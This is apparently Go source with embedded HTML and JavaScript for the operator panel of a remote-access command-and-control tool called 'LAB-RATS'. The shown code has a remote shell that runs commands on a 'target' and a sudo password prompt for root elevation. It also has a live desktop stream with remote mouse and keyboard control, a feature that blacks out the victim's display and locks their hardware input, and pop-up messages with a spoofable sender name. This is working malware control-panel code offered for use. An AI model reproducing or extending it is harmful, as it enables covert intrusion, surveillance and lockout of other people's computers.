  const status = document.getElementById('passcode-update-status');
  if (!input || !input.value.trim()) return;
  const newPass = input.value.trim();
  fetch(getEndpointUrl('terminal/update-passcode'), {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'new_password=' + encodeURIComponent(newPass)
  })
  .then(r => r.json())
  .then(data => {
    if (data.success) {
      sessionStorage.setItem('c2_passcode', newPass);
      if (status) {
        status.innerText = 'PASSCODE_UPDATED: New passcode active!';
        status.style.color = 'var(--neon-green)';
      }
      input.value = '';
    } else {
      if (status) {
        status.innerText = 'UPDATE_FAILED: ' + (data.error || 'Failed to update');
        status.style.color = 'var(--danger)';
      }
    }
  })
  .catch(err => {
    if (status) {
      status.innerText = 'UPDATE_ERROR: Request failed';
      status.style.color = 'var(--danger)';
    }
  });
}

function elevateRoot() {
  const modal = document.getElementById('sudo-modal');
  const input = document.getElementById('sudo-pass-val');
  if (modal && input) {
    input.value = '';
    modal.style.display = 'flex';
    setTimeout(() => input.focus(), 100);
  }
}

function closeSudoModal() {
  const modal = document.getElementById('sudo-modal');
  if (modal) modal.style.display = 'none';
}

function submitSudoPass() {
  const input = document.getElementById('sudo-pass-val');
  if (input && input.value !== '') {
    const pass = input.value;
    closeSudoModal();
    const cmdInput = document.getElementById('shell-cmd');
    if (cmdInput) {
      cmdInput.value = 'set-sudo ' + pass;
      executeShell();
    }
  }
}

function getEndpointUrl(endpoint) {
  let base = window.location.pathname;
  if (base.endsWith('/')) base = base.slice(0, -1);
  if (base.endsWith('/terminal')) {
    base = base.substring(0, base.lastIndexOf('/'));
  }
  let url = (base ? base : '') + '/' + endpoint;
  const currentParams = new URLSearchParams(window.location.search);
  const storedKey = sessionStorage.getItem('c2_passcode');
  const params = [];
  if (currentParams.has('key')) {
    params.push('key=' + encodeURIComponent(currentParams.get('key')));
  } else if (storedKey) {
    params.push('key=' + encodeURIComponent(storedKey));
  }
  if (currentParams.has('deviceId')) {
    params.push('deviceId=' + encodeURIComponent(currentParams.get('deviceId')));
  }
  if (params.length > 0) {
    url += (url.includes('?') ? '&' : '?') + params.join('&');
  }
  return url;
}

function executeShell() {
  const input = document.getElementById('shell-cmd');
  const output = document.getElementById('shell-output');
  if(!input || !input.value.trim()) return;
  const cmd = input.value.trim();
  input.value = '';

  if (cmd.toLowerCase() === 'clear') {
    output.innerHTML = '';
    return;
  }

  if (commandHistory.length === 0 || commandHistory[commandHistory.length - 1] !== cmd) {
    commandHistory.push(cmd);
  }
  historyIndex = commandHistory.length;

  output.innerHTML += '<div><span style="color:var(--neon-yellow); font-family: \'JetBrains Mono\', monospace;">$ ' + escapeHtml(cmd) + '</span></div>';

  fetch(getEndpointUrl('terminal/exec'), {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'cmd=' + encodeURIComponent(cmd)
  })
  .then(r => r.json())
  .then(data => {
    output.innerHTML += '<pre style="color:var(--terminal-green); font-family: \'JetBrains Mono\', monospace; margin:5px 0; white-space: pre-wrap; word-break: break-all;">' + escapeHtml(data.output) + '</pre>';
    output.scrollTop = output.scrollHeight;
    const prompt = document.getElementById('terminal-prompt');
    const sudoBtn = document.getElementById('sudo-btn');
    if (data.isRoot) {
      if (prompt && data.pwd) {
        prompt.innerText = 'root@target:' + data.pwd + '#';
        prompt.style.color = 'var(--danger)';
      }
      if (sudoBtn) {
        sudoBtn.style.borderColor = 'var(--neon-green)';
        sudoBtn.style.color = 'var(--neon-green)';
        sudoBtn.style.background = 'rgba(57, 255, 20, 0.15)';
        sudoBtn.style.fontWeight = 'bold';
        sudoBtn.innerText = 'ROOT ACTIVE';
      }
    } else {
      if (prompt && data.pwd) {
        prompt.innerText = 'target:' + data.pwd + '$';
        prompt.style.color = 'var(--terminal-green)';
      }
      if (sudoBtn) {
        sudoBtn.style.borderColor = 'var(--danger)';
        sudoBtn.style.color = 'var(--danger)';
        sudoBtn.style.background = 'rgba(255, 49, 49, 0.12)';
        sudoBtn.style.fontWeight = 'normal';
        sudoBtn.innerText = 'ELEVATE ROOT';
      }
    }
  })
  .catch(err => {
    output.innerHTML += '<div style="color:var(--danger);">[ERROR] Command dispatch failed.</div>';
  });
}

function sendQuickCmd(cmd) {
  const el = document.getElementById('shell-cmd');
  if(el) { el.value = cmd; executeShell(); }
}

function escapeHtml(text) {
  return text.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}

const cmdInput = document.getElementById('shell-cmd');
if (cmdInput) {
  cmdInput.addEventListener('keydown', function(e) {
    if (e.key === 'ArrowUp') {
      e.preventDefault();
      if (commandHistory.length > 0) {
        if (historyIndex > 0) {
          historyIndex--;
        }
        cmdInput.value = commandHistory[historyIndex] || '';
      }
    } else if (e.key === 'ArrowDown') {
      e.preventDefault();
      if (commandHistory.length > 0) {
        if (historyIndex < commandHistory.length - 1) {
          historyIndex++;
          cmdInput.value = commandHistory[historyIndex] || '';
        } else {
          historyIndex = commandHistory.length;
          cmdInput.value = '';
        }
      }
    } else if (e.key === 'Enter') {
      executeShell();
    }
  });

  fetch(getEndpointUrl('terminal/targets'))
  .then(r => r.json())
  .then(data => {
    if (data && data.targets && data.targets[0] && data.targets[0].deviceId) {
      const aliasName = data.targets[0].deviceId;
      const targetTd = document.querySelector('table tbody tr td:first-child');
      if (targetTd && aliasName) {
        targetTd.innerText = aliasName;
      }
    }
  }).catch(() => {});
}
</script>
%s
</body>
</html>`, navHeader, sessionID, deviceID, strings.Title(runtime.GOOS), runtime.GOARCH, runtime.GOOS, runtime.GOARCH, getLocalIP(), lastCheckIn, runtime.GOOS, runtime.GOARCH, currentDir, sudoBtnStyle, sudoBtnText, renderSessionCard(), renderAgentFooter())
	return html
}

func renderGhostPage(key string) string {
	navHeader := renderNavHeader("ghost", key)
	footer := renderAgentFooter()
	pageHtml := `<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
<title>LAB-RATS | DESKTOP SCREEN STREAM</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }

/* PC Layout Styling */
.ghost-viewport-box {
  margin: 20px auto;
  width: 100%;
  max-width: 1080px;
  min-height: 560px;
  touch-action: none !important;
  user-select: none !important;
  -webkit-user-select: none !important;
  aspect-ratio: 16/9;
  background: #000;
  border: 2px solid var(--neon-cyan);
  border-radius: 12px;
  overflow: hidden;
  padding: 8px;
  cursor: crosshair;
  box-sizing: border-box;
  display: flex;
  align-items: center;
  justify-content: center;
  position: relative;
}

.pc-scroll-bar {
  display: flex;
  gap: 12px;
  justify-content: center;
  margin: 12px auto;
  width: 100%;
  max-width: 680px;
}

#pc-fullscreen-btn {
  display: flex !important;
}

.reset-zoom-btn {
  display: none !important;
}

.fullscreen-scroll-overlay {
  display: none !important;
  position: absolute;
  right: 18px;
  top: 50%;
  transform: translateY(-50%);
  flex-direction: column;
  gap: 12px;
  z-index: 100;
  pointer-events: auto;
}

.ghost-viewport-box:fullscreen .fullscreen-scroll-overlay,
.ghost-viewport-box:-webkit-full-screen .fullscreen-scroll-overlay {
  display: flex !important;
}

.fs-scroll-btn {
  width: 48px;
  height: 48px;
  padding: 0 !important;
  border-color: var(--neon-cyan) !important;
  color: var(--neon-cyan) !important;
  background: rgba(4, 10, 18, 0.85) !important;
  backdrop-filter: blur(8px);
  font-size: 1.3rem !important;
  display: flex;
  align-items: center;
  justify-content: center;
  border-radius: 12px !important;
  box-shadow: 0 0 15px rgba(0, 242, 255, 0.3);
  cursor: pointer;
}

.ghost-viewport-box:fullscreen {
  width: 100vw !important;
  height: 100vh !important;
  max-width: 100vw !important;
  max-height: 100vh !important;
  min-height: 100vh !important;
  border: none !important;
  border-radius: 0 !important;
  margin: 0 !important;
  padding: 0 !important;
  background: #000 !important;
}
.ghost-viewport-box:-webkit-full-screen {
  width: 100vw !important;
  height: 100vh !important;
  max-width: 100vw !important;
  max-height: 100vh !important;
  min-height: 100vh !important;
  border: none !important;
  border-radius: 0 !important;
  margin: 0 !important;
  padding: 0 !important;
  background: #000 !important;
}

.mobile-touchpad-container,
div.mobile-touchpad-container,
.mobile-chat-controls,
div.mobile-chat-controls,
div.card div.mobile-chat-controls {
  display: none !important;
  visibility: hidden !important;
}

#desktop-feed[src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"], #desktop-feed[src=""], #desktop-feed:not([src]) {
  display: none !important;
  opacity: 0 !important;
  visibility: hidden !important;
}

/* Mobile Layout Styling */
@media (max-width: 768px) {
  .pc-chat-header-controls,
  .pc-chat-bottom-controls,
  div.pc-chat-header-controls,
  div.pc-chat-bottom-controls {
    display: none !important;
    visibility: hidden !important;
  }
  .mobile-chat-controls,
  div.mobile-chat-controls,
  div.card div.mobile-chat-controls {
    display: flex !important;
    visibility: visible !important;
  }
  .mobile-touchpad-container,
  div.mobile-touchpad-container {
    display: flex !important;
    visibility: visible !important;
    margin-top: 1.2cm !important;
    margin-bottom: 12px !important;
    margin-left: auto !important;
    margin-right: auto !important;
    width: 100% !important;
    max-width: 1040px !important;
    gap: 10px !important;
    align-items: stretch !important;
    box-sizing: border-box !important;
  }
  .container, .card {
    width: 100% !important;
    max-width: 100% !important;
    box-sizing: border-box !important;
  }
  #pc-fullscreen-btn {
    display: none !important;
  }
  .reset-zoom-btn {
    display: flex !important;
  }
  .fullscreen-scroll-overlay {
    display: none !important;
  }
  .ghost-viewport-box {
    width: 100% !important;
    max-width: 100% !important;
    height: 78vw !important;
    min-height: 300px !important;
    max-height: 570px !important;
    margin: 8px auto !important;
    padding: 4px !important;
    position: relative !important;
    overflow: hidden !important;
    box-sizing: border-box !important;
    display: flex !important;
    align-items: center !important;
    justify-content: center !important;
  }
  #desktop-feed {
    width: 100% !important;
    height: 100% !important;
    max-width: 100% !important;
    max-height: 100% !important;
    object-fit: contain !important;
    display: block !important;
  }
  .pc-scroll-bar {
    display: none !important;
  }
  #touchpad-area {
    height: 160px !important;
  }
}
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  {{NAV_HEADER}}
  <div class="card" style="border-left: 3px solid var(--neon-cyan); text-align: center;">
    <!-- Display Blackout & Input Lock Control Card (Positioned Above Screen Feed) -->
    <div style="background: rgba(0,0,0,0.5); border: 1px solid rgba(0, 242, 255, 0.3); border-radius: 12px; padding: 12px 16px; margin-bottom: 20px; box-sizing: border-box;">
      <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom: 12px; border-bottom: 1px solid rgba(0,242,255,0.25); padding-bottom: 8px;">
        <div style="font-size: 0.85rem; color: var(--neon-cyan); font-weight: bold; font-family: 'Orbitron', sans-serif !important;">TARGET DISPLAY BLACKOUT &amp; HARDWARE INPUT LOCK <span class="info-trigger" onclick="showInfo(event, 'BLACKOUT_LOCK', 'Power off physical display &amp; freeze target hardware mouse &amp; keyboard input while keeping remote C2 screen feed visible &amp; unlocked.')">INFO</span></div>
        <div id="blackout-badge" style="font-size: 0.68rem; color: var(--neon-green); font-family: monospace; font-weight: bold;">STATUS: DISPLAY ACTIVE</div>
      </div>
      <div style="display: flex; justify-content: center; width: 100%;">
        <button id="blackout-toggle-btn" type="button" onclick="toggleBlackout()" class="btn btn-small" style="width: 100%; max-width: 580px; border-color: var(--danger) !important; color: var(--danger) !important; background: rgba(255, 49, 49, 0.12) !important; font-family: 'Orbitron', sans-serif !important; padding: 10px 18px !important; font-size: 0.75rem !important; white-space: nowrap !important;">BLACKOUT &amp; LOCK</button>
      </div>
    </div>

    <h2 style="color: var(--neon-cyan); text-align: left !important; font-family: 'Orbitron', sans-serif !important; font-size: 1.52rem;">LIVE_DESKTOP_SCREEN <span class="info-trigger" onclick="showInfo(event, 'LIVE_DESKTOP_SCREEN', 'Real-time interactive desktop screen stream. Click or touch anywhere on the feed to control the target computer.')">INFO</span></h2>

    <div class="ghost-viewport-box">
      <div id="ghost-placeholder" style="position: absolute; color: var(--neon-cyan); font-family: 'Orbitron', sans-serif !important; font-size: 0.8rem; letter-spacing: 2px; font-weight: bold; pointer-events: none; text-shadow: 0 0 15px var(--neon-cyan);">REMOTE UPLINK READY</div>
      <img id="desktop-feed" style="width: 100%; height: 100%; object-fit: contain; display: none; border-radius: 8px; user-select: none; -webkit-user-drag: none; background: transparent; position: relative; z-index: 2;" src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" alt="" onerror="this.style.display='none'">
      <div id="virtual-cursor" style="position: absolute; width: 26px; height: 26px; pointer-events: none; z-index: 10; display: none; filter: drop-shadow(0 0 8px #00f2ff);">
        <svg width="26" height="26" viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg">
          <path d="M3 3L10.07 19.97L13.58 12.58L20.97 9.07L3 3Z" fill="#00f2ff" stroke="#000" stroke-width="1.5" stroke-linejoin="round"/>
        </svg>
      </div>

      <!-- Floating Scroll Overlay inside Fullscreen / Screen Feed Box -->
      <div class="fullscreen-scroll-overlay">
        <button type="button" onclick="dispatchBtnScroll('up')" class="btn btn-small fs-scroll-btn" title="Scroll Up">▲</button>
        <button type="button" onclick="dispatchBtnScroll('down')" class="btn btn-small fs-scroll-btn" title="Scroll Down">▼</button>
      </div>
    </div>

    <!-- Dedicated PC Scroll Controls (Full Width of Viewport Box) -->
    <div class="pc-scroll-bar">
      <button type="button" onclick="dispatchBtnScroll('up')" class="btn btn-small" style="flex: 1; border-color: var(--neon-cyan) !important; color: var(--neon-cyan) !important; background: rgba(0, 242, 255, 0.1) !important; font-family: 'Orbitron', sans-serif !important; font-size: 0.75rem !important; padding: 10px 0 !important;">▲ SCROLL UP</button>
      <button type="button" onclick="dispatchBtnScroll('down')" class="btn btn-small" style="flex: 1; border-color: var(--neon-cyan) !important; color: var(--neon-cyan) !important; background: rgba(0, 242, 255, 0.1) !important; font-family: 'Orbitron', sans-serif !important; font-size: 0.75rem !important; padding: 10px 0 !important;">▼ SCROLL DOWN</button>
    </div>

    <!-- Mobile Touchpad & Scroll Buttons Container (Positioned Directly Below Screen Feed) -->
    <div class="mobile-touchpad-container">
      <div style="display: flex; flex-direction: column; gap: 8px; flex: 1;">
        <!-- Touchpad Area -->
        <div id="touchpad-area" style="flex: 1; height: 160px; background: rgba(4, 10, 18, 0.85); border: 1px solid rgba(0, 242, 255, 0.35); border-radius: 16px; position: relative; cursor: crosshair; user-select: none; -webkit-user-select: none; touch-action: none; display: flex; align-items: center; justify-content: center; box-shadow: 0 0 20px rgba(0, 242, 255, 0.1);">
          <div style="position: absolute; top: 12px; left: 14px; color: var(--neon-cyan); font-size: 1rem; opacity: 0.8; font-family: monospace; pointer-events: none;">┌</div>
          <div style="position: absolute; top: 12px; right: 14px; color: var(--neon-cyan); font-size: 1rem; opacity: 0.8; font-family: monospace; pointer-events: none;">┐</div>
          <div style="position: absolute; bottom: 12px; left: 14px; color: var(--neon-cyan); font-size: 1rem; opacity: 0.8; font-family: monospace; pointer-events: none;">└</div>
          <div style="position: absolute; bottom: 12px; right: 14px; color: var(--neon-cyan); font-size: 1rem; opacity: 0.8; font-family: monospace; pointer-events: none;">┘</div>
          <span style="color: rgba(255,255,255,0.6); font-family: 'Orbitron', sans-serif !important; font-size: 0.85rem; letter-spacing: 2px; pointer-events: none;">Touchpad Pointer</span>
        </div>

        <!-- Dedicated Left / Right Click Buttons -->
        <div style="display: flex; gap: 8px; width: 100%;">
          <button type="button" onclick="dispatchVirtualClick('left')" class="btn btn-small" style="flex: 1; border-color: var(--neon-green) !important; color: var(--neon-green) !important; background: rgba(57, 255, 20, 0.12) !important; font-family: 'Orbitron', sans-serif !important; font-size: 0.75rem !important; padding: 10px 0 !important; border-radius: 8px !important;">LEFT CLICK</button>
          <button type="button" onclick="dispatchVirtualClick('right')" class="btn btn-small" style="flex: 1; border-color: var(--neon-yellow) !important; color: var(--neon-yellow) !important; background: rgba(255, 255, 0, 0.12) !important; font-family: 'Orbitron', sans-serif !important; font-size: 0.75rem !important; padding: 10px 0 !important; border-radius: 8px !important;">RIGHT CLICK</button>
        </div>
      </div>

      <!-- Mobile Slim Arrow Scroll Buttons -->
      <div style="display: flex; flex-direction: column; gap: 8px; width: 54px; box-sizing: border-box; flex-shrink: 0;">
        <button type="button" onclick="dispatchBtnScroll('up')" class="btn btn-small" style="flex: 1; padding: 0 !important; border-color: var(--neon-cyan) !important; color: var(--neon-cyan) !important; background: rgba(0, 242, 255, 0.12) !important; font-family: sans-serif !important; font-size: 1.25rem !important; display: flex; align-items: center; justify-content: center; box-shadow: 0 0 10px rgba(0, 242, 255, 0.15); border-radius: 10px !important;" title="Scroll Up">▲</button>
        <button type="button" onclick="dispatchBtnScroll('down')" class="btn btn-small" style="flex: 1; padding: 0 !important; border-color: var(--neon-cyan) !important; color: var(--neon-cyan) !important; background: rgba(0, 242, 255, 0.12) !important; font-family: sans-serif !important; font-size: 1.25rem !important; display: flex; align-items: center; justify-content: center; box-shadow: 0 0 10px rgba(0, 242, 255, 0.15); border-radius: 10px !important;" title="Scroll Down">▼</button>
      </div>
    </div>

    <!-- Single Row Controls: START STREAM, RESET (Mobile Only), SCREENSHOT, FULL SCREEN (PC Only) -->
    <div style="display: flex; gap: 8px; justify-content: center; align-items: center; width: 100%; max-width: 680px; margin: 15px auto 0 auto; flex-wrap: nowrap;">
      <button id="ghost-toggle-btn" onclick="toggleGhostStream()" class="btn btn-small" style="flex: 1; border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.08); font-family: 'Orbitron', sans-serif !important; padding: 10px 0 !important; font-size: 0.75rem !important; white-space: nowrap !important;">START STREAM</button>
      <button onclick="adjustZoom(0)" class="btn btn-small reset-zoom-btn" style="display: none !important; flex: 1; border-color: #555; color: #aaa; background: transparent; font-family: 'Orbitron', sans-serif !important; padding: 10px 0 !important; font-size: 0.75rem !important; white-space: nowrap !important;">RESET (<span id="zoom-val">100%</span>)</button>
      <button onclick="snapGhostScreenshot()" class="btn btn-small" style="flex: 1; border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.08); font-family: 'Orbitron', sans-serif !important; padding: 10px 0 !important; font-size: 0.75rem !important; white-space: nowrap !important;">SCREENSHOT</button>
      <button id="pc-fullscreen-btn" type="button" onclick="togglePcFullscreen()" class="btn btn-small" style="flex: 1; border-color: var(--neon-cyan) !important; color: var(--neon-cyan) !important; background: rgba(0, 242, 255, 0.08) !important; font-family: 'Orbitron', sans-serif !important; padding: 10px 0 !important; font-size: 0.75rem !important; white-space: nowrap !important;">⛶ FULL SCREEN</button>
    </div>

    <!-- Auto-Expanding Remote Text Input Box (Matched to 680px Length of 3 Buttons Above) -->
    <div style="margin: 15px auto 10px auto; width: 100%; max-width: 680px; display: flex; gap: 10px; align-items: flex-end; box-sizing: border-box;">
      <textarea id="remote-text-input" rows="1" oninput="autoExpandInput(this)" onkeydown="if(event.key==='Enter'&&!event.shiftKey){event.preventDefault();sendTargetText();}" placeholder="Type text to dispatch onto target computer..." style="flex: 1; padding: 12px 16px; background: rgba(4, 8, 12, 0.75); border: 1px solid var(--neon-cyan); color: #fff; font-family: 'JetBrains Mono', monospace; font-size: 0.85rem; border-radius: 8px; outline: none; box-sizing: border-box; min-height: 44px; max-height: 180px; resize: none; overflow-y: auto; line-height: 1.4;"></textarea>
      <button type="button" onclick="sendTargetText()" class="btn btn-small" style="border-color: var(--neon-green) !important; color: var(--neon-green) !important; background: rgba(57, 255, 20, 0.1) !important; padding: 0 24px !important; height: 44px !important; font-family: 'Orbitron', sans-serif !important; font-size: 0.75rem !important; flex-shrink: 0; display: inline-flex; align-items: center; justify-content: center;">SEND TEXT</button>
    </div>

    <div id="ghost-status" style="margin-top: 15px; font-size: 0.72rem; color: #888; font-family: monospace;">STATUS: READY</div>
  </div>

  <!-- Target Live Chat Hub Card -->
  <div class="card" style="border-left: 3px solid var(--neon-cyan); margin-top: 20px; text-align: left !important;">
    <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:15px; flex-wrap:wrap; gap:10px;">
      <h2 style="color:var(--neon-cyan); margin:0; font-size: 1.35rem; font-family: 'Orbitron', sans-serif !important;">💬 TARGET_GHOST_CHAT <span class="info-trigger" onclick="showInfo(event, 'TARGET_GHOST_CHAT', 'Pops interactive 2-way chat message boxes onto target computer screen with customizable sender name.')">INFO</span></h2>

      <div class="pc-chat-header-controls" style="display:flex; gap:12px; align-items:center;">
        <input id="operator-sender-input-pc" type="text" placeholder="Sender Name (Default: NEW MESSAGE)" style="width:280px; background:#000; border:1px solid var(--neon-cyan); color:#00f2ff; padding:8px 12px; border-radius:8px; outline:none; font-family: 'JetBrains Mono', monospace; font-size:0.75rem; height:36px; box-sizing:border-box;">
        <button type="button" onclick="clearTargetChatHistory()" class="btn btn-small" style="border-color:var(--neon-yellow) !important; color:var(--neon-yellow) !important; margin:0; height:36px !important; font-family: 'Orbitron', sans-serif !important;">CLEAR CHAT</button>
      </div>
    </div>

    <div id="chat-thread-container" class="terminal-text" style="height:280px; width:100%; overflow-y:auto; border:1px solid rgba(0, 242, 255, 0.2); background: rgba(0,0,0,0.6); padding:12px; box-sizing:border-box; display:flex; flex-direction:column; gap:10px; margin-bottom:15px; border-radius: 8px;">
      [STANDBY] Type a message below to pop up a live chat box onto target screen...
    </div>

    <!-- PC Bottom Controls Row: 📷 + Type Message Input + SEND TO TARGET -->
    <div class="pc-chat-bottom-controls" style="display:flex; gap:10px; align-items:center; width:100%; box-sizing:border-box;">
      <label class="btn btn-small" style="border-color:var(--neon-cyan) !important; color:var(--neon-cyan) !important; cursor:pointer; margin:0; display:inline-flex; align-items:center; justify-content:center; padding:10px 14px; font-family: 'Orbitron', sans-serif !important; height:42px !important; box-sizing:border-box;" title="Attach Image">📷<input type="file" id="operator-img-input" accept="image/*" onchange="sendOperatorImage(this)" style="display:none;"></label>
      <input id="operator-msg-input" type="text" placeholder="Type Message to pop-up on target screen" onkeypress="if(event.key==='Enter'){sendOperatorMessage();}" style="flex:1; background:#000; border:1px solid var(--neon-cyan); color:#fff; padding:10px 18px; border-radius:8px; outline:none; font-family: 'JetBrains Mono', monospace; height:42px; box-sizing:border-box;">
      <button type="button" onclick="sendOperatorMessage()" class="btn btn-small" style="border-color:var(--neon-cyan) !important; color:var(--neon-cyan) !important; background:rgba(0,242,255,0.08) !important; height:42px !important; margin:0; padding:0 22px !important; font-family: 'Orbitron', sans-serif !important; border-radius:8px !important; white-space:nowrap; flex-shrink:0;">SEND TO TARGET</button>
    </div>

    <!-- Mobile Bottom Controls Rows: Stacked 3 Rows -->
    <div class="mobile-chat-controls" style="flex-direction:column; gap:10px; width:100%; box-sizing:border-box;">
      <div style="display:flex; gap:10px; align-items:center; width:100%;">
        <label class="btn btn-small" style="border-color:var(--neon-cyan) !important; color:var(--neon-cyan) !important; cursor:pointer; margin:0; display:inline-flex; align-items:center; justify-content:center; padding:10px 14px; font-family: 'Orbitron', sans-serif !important;" title="Attach Image">📷<input type="file" id="operator-img-input-mob" accept="image/*" onchange="sendOperatorImage(this)" style="display:none;"></label>
        <button type="button" onclick="clearTargetChatHistory()" class="btn btn-small" style="border-color:var(--neon-yellow) !important; color:var(--neon-yellow) !important; margin:0; font-family: 'Orbitron', sans-serif !important;">CLEAR CHAT</button>
      </div>

      <div style="width:100%;">
        <input id="operator-sender-input" type="text" placeholder="Sender Name (Default: NEW MESSAGE)" style="width:100%; background:#000; border:1px solid var(--neon-cyan); color:#00f2ff; padding:10px 14px; border-radius:8px; outline:none; font-family: 'JetBrains Mono', monospace; height:42px; box-sizing:border-box;">
      </div>

      <div style="display:flex; gap:10px; align-items:center; width:100%;">
        <input id="operator-msg-input-mob" type="text" placeholder="Type Message to pop up on target screen" onkeypress="if(event.key==='Enter'){sendOperatorMessage();}" style="flex:1; min-width:0; background:#000; border:1px solid var(--neon-cyan); color:#fff; padding:10px 14px; border-radius:8px; outline:none; font-family: 'JetBrains Mono', monospace; height:42px; box-sizing:border-box;">
        <button type="button" onclick="sendOperatorMessage()" class="btn btn-small" style="border-color:var(--neon-cyan) !important; color:var(--neon-cyan) !important; background:rgba(0,242,255,0.08) !important; height:42px !important; margin:0; padding:0 18px !important; font-family: 'Orbitron', sans-serif !important; white-space:nowrap; flex-shrink:0;">SEND TO TARGET</button>
      </div>
    </div>
  </div>
</div>
<script>
// Global State Variables (Declared at top to prevent ReferenceError)
let ghostStreamActive = false;

let isBlackoutActiveGlobal = false;

function toggleBlackout() {
  const btn = document.getElementById('blackout-toggle-btn');
  const badge = document.getElementById('blackout-badge');

  isBlackoutActiveGlobal = !isBlackoutActiveGlobal;
  const endpoint = isBlackoutActiveGlobal ? 'device/blackout' : 'device/unblackout';

  if (isBlackoutActiveGlobal) {
    if (btn) {
      btn.innerText = 'RESTORE DISPLAY';
      btn.style.borderColor = 'var(--neon-green)';
      btn.style.color = 'var(--neon-green)';
      btn.style.background = 'rgba(57, 255, 20, 0.15)';
      btn.style.fontWeight = 'bold';
    }
    if (badge) {
      badge.innerText = 'STATUS: BLACKOUT ACTIVE [INPUT LOCKED]';
      badge.style.color = 'var(--danger)';
    }
  } else {
    if (btn) {
      btn.innerText = 'BLACKOUT & LOCK';
      btn.style.borderColor = 'var(--danger)';
      btn.style.color = 'var(--danger)';
      btn.style.background = 'rgba(255, 49, 49, 0.12)';
      btn.style.fontWeight = 'normal';
    }
    if (badge) {
      badge.innerText = 'STATUS: DISPLAY ACTIVE';
      badge.style.color = 'var(--neon-green)';
    }
  }

  fetch(getEndpointUrl(endpoint), { method: 'POST' })
  .then(r => r.json())
  .catch(() => {});
}
let currentZoom = 1.0;
let panX = 0;
let panY = 0;
let initialPinchDist = null;
let initialZoom = 1.0;
let isPanning = false;
let panStartX = 0;
let panStartY = 0;
let virtualX = 50;
let virtualY = 50;

function updateFeedTransform() {
  const feed = document.getElementById('desktop-feed');
  if (feed) {
    feed.style.transform = 'translate(' + panX + 'px, ' + panY + 'px) scale(' + currentZoom + ')';
    feed.style.transformOrigin = 'center center';
    feed.style.transition = isPanning ? 'none' : 'transform 0.15s ease-out';
  }
  const val = document.getElementById('zoom-val');
  if (val) val.innerText = Math.round(currentZoom * 100) + '%%';
  updateVirtualCursorUI();
}

function adjustZoom(delta) {
  if (delta === 0) {
    currentZoom = 1.0;
    panX = 0;
    panY = 0;
  } else {
    currentZoom = Math.max(0.2, Math.min(4.0, currentZoom + delta));
  }
  updateFeedTransform();
}

function dispatchBtnScroll(dir) {
  if (!ghostStreamActive) return;
  const dy = (dir === 'up') ? 6 : -6;
  fetch(getEndpointUrl('ghost/scroll?dy=' + dy));
  const statusEl = document.getElementById('ghost-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: DISPATCHED_SCROLL (' + dir.toUpperCase() + ')';
    statusEl.style.color = 'var(--neon-cyan)';
  }
}

let lastDispatchClickTime = 0;

function dispatchVirtualClick(btnType) {
  if (!ghostStreamActive) return;
  const now = Date.now();
  if (now - lastDispatchClickTime < 250) return;
  lastDispatchClickTime = now;

  const px = Math.round(virtualX);
  const py = Math.round(virtualY);
  const statusEl = document.getElementById('ghost-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: DISPATCHED_' + (btnType || 'left').toUpperCase() + '_CLICK -> X:' + px + '%% Y:' + py + '%%';
    statusEl.style.color = 'var(--neon-green)';
  }
  fetch(getEndpointUrl('ghost/click?percentX=' + px + '&percentY=' + py + '&btn=' + (btnType || 'left')));
}

window.addEventListener('DOMContentLoaded', function() {
  function getImageContentBounds(feed) {
    const rect = feed.getBoundingClientRect();
    const natW = feed.naturalWidth || rect.width;
    const natH = feed.naturalHeight || rect.height;
    if (!natW || !natH || !rect.width || !rect.height) {
      return { left: rect.left, top: rect.top, width: rect.width, height: rect.height };
    }
    const imgRatio = natW / natH;
    const containerRatio = rect.width / rect.height;
    let renderW, renderH, offX, offY;
    if (containerRatio > imgRatio) {
      renderH = rect.height;
      renderW = rect.height * imgRatio;
      offX = (rect.width - renderW) / 2;
      offY = 0;
    } else {
      renderW = rect.width;
      renderH = rect.width / imgRatio;
      offX = 0;
      offY = (rect.height - renderH) / 2;
    }
    return {
      left: rect.left + offX,
      top: rect.top + offY,
      width: renderW,
      height: renderH
    };
  }

  const feed = document.getElementById('desktop-feed');
  if (feed) {
    feed.addEventListener('wheel', function(e) {
      if (!ghostStreamActive) return;
      e.preventDefault();
      const dy = e.deltaY > 0 ? -4 : 4;
      fetch(getEndpointUrl('ghost/scroll?dy=' + dy));
    }, { passive: false });

    feed.addEventListener('click', function(e) {
      e.preventDefault();
      if (!ghostStreamActive) return;
      const now = Date.now();
      if (now - lastDispatchClickTime < 250) return;
      lastDispatchClickTime = now;

      const bounds = getImageContentBounds(feed);
      const relX = e.clientX - bounds.left;
      const relY = e.clientY - bounds.top;
      const px = Math.min(100, Math.max(0, Math.round((relX / bounds.width) * 100)));
      const py = Math.min(100, Math.max(0, Math.round((relY / bounds.height) * 100)));

      const statusEl = document.getElementById('ghost-status');
      if (statusEl) {
        statusEl.innerText = 'STATUS: DISPATCHED_CLICK -> X:' + px + '%% Y:' + py + '%%';
        statusEl.style.color = 'var(--neon-green)';
      }
      fetch(getEndpointUrl('ghost/click?percentX=' + px + '&percentY=' + py));
    });
  }

  function updateVirtualCursorUI() {
    const feed = document.getElementById('desktop-feed');
    const vc = document.getElementById('virtual-cursor');
